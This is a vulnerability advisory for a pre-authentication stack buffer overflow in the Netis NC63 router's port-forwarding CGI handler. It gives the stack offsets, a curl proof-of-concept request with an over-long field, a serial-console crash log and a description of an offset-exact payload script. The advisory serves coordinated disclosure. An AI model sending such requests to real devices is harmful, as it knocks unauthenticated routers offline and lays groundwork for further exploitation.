# Netis NC63 — Pre-authentication stack buffer overflow in the port forwarding handler (portFwList)

> **Status:** CVE: Not assigned (identifier requested). Vendor notification: pending. Repository published for coordinated disclosure.

## Summary

The port forwarding handler `FUN_004123c4` concatenates five request fields (`ipAddr`, `proto`, `extPort`,
`intPort` and the Base64-decoded `comment`) into a 128-byte stack buffer with unguarded `strcpy()` calls.
The saved return address lies 296 bytes above the buffer. A single long field overflows the frame, and the
CGI dies inside the handler with a wild write.

## Affected Product

| | |
|---|---|
| Vendor | Netis |
| Product | NC63 |
| Firmware | V3.0.0.3327 (version string reported by the device: `Netis(NC63)-V3.0.0.3327`) |
| Architecture | MIPS32 little-endian, uClibc, no PIE |
| Component | `/bin/netis.cgi`, handler `FUN_004123c4` (`portFwList`, dispatch entry MAP[22]) |
| Type | Stack-based Buffer Overflow (CWE-121) / Out-of-bounds Write (CWE-787) |
| Authentication required | **None** |

## Root Cause

`FUN_004123c4` builds the record in a `0x180`-byte frame. It performs `strcpy(dst, ipAddr)`, then appends
`proto`, `extPort`, `intPort` and finally the Base64-decoded `comment` with further `strcpy()` calls — five
unbounded copies. The buffer starts at `$fp+0x54`, the saved `$fp` is at offset 292 and the saved `$ra` at
296. The comment decoder `FUN_00402bd4` itself has no output bound, so the final copy length is
attacker-controlled as well. The dispatcher chain performs no authentication check and the handler never
reads `/tmp/boa_auth`.

## Proof of Concept (non-destructive)

```bash
curl -s -X POST --data-binary \
  "portFwList=add&ipAddr=<over-long value>&proto=1&extPort=1&intPort=1&comment=QQ==" \
  http://<router>/cgi-bin/skk_set.cgi
```

`QQ==` decodes to a single byte; the overflow is driven by `ipAddr` in the first `strcpy()`.

### Observed result

Taken from the serial console of the rehosted device:

```
***** skk_set 2258
----------[portFwList=add]-----------
do_page_fault(): sending SIGSEGV to netis.cgi for invalid write access to 7f88f000
epc = 775ff3bc in libuClibc-0.9.33.so[775df000+42000]
ra  = 004125d0 in netis.cgi[400000+24000]
potentially unexpected fatal signal 11.
```

`ra = 0x004125d0` falls inside `FUN_004123c4`, immediately after the `jal strcpy` at `0x4125c8` — i.e. the
fault occurs in the handler's own concatenation. The fault is an **invalid write** to `0x7f88f000`, an
address above the top of the stack mapping, meaning the concatenation chain pushed its destination out of
the frame. The same run also recorded a second SIGSEGV with `ra = 0x00405170` (inside the parameter getter
`FUN_00405124`) and `BadVA = 0x0000000c`, showing that the first 300-byte `strcpy()` also overwrote the
handler's saved parameter-list head at `$fp+0x180`.

`evidence/serial_crash_portfw.txt` contains the full excerpt reproduced above.

## Impact

Unauthenticated denial of service and a stack overwrite that corrupts control data (saved `$fp` / `$ra`)
with attacker bytes; the handler is one of the most reachable attack surfaces of the device.

Reaching a specific saved-`$ra` value was attempted with three payload shapes, and all of them crashed on a
wild write before the epilogue, so **code execution is not claimed** — the demonstrated impact is
availability. The PoC below still builds the offset-exact payload (292 filler + `CCCC` + `DDDD` at
offset 296), because that is the shape needed if the pre-epilogue wild write can be avoided.

## CVSS 3.1

`CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` — **6.5** (researcher self-assessment).

## Relationship to existing advisories

A different handler from the Base64-encoder overflows (advisory #4) and from the generic MIB value parser
(advisory #2): here the overflow comes from five `strcpy()` calls in the port-forwarding record builder, not
from an encoder's output size or from a MIB type dispatch.

## Repository files

| File | Content |
|---|---|
| `README.md` | This advisory |
| `poc/poc_find0007_portfw.py` | Builds the offset-exact payload (default 300 bytes) and sends it |
| `evidence/serial_crash_portfw.txt` | Serial-console excerpt (fault address, `epc`, `ra`) |

The script sends the request documented above; the serial capture is the evidence for what happens when
it is run.
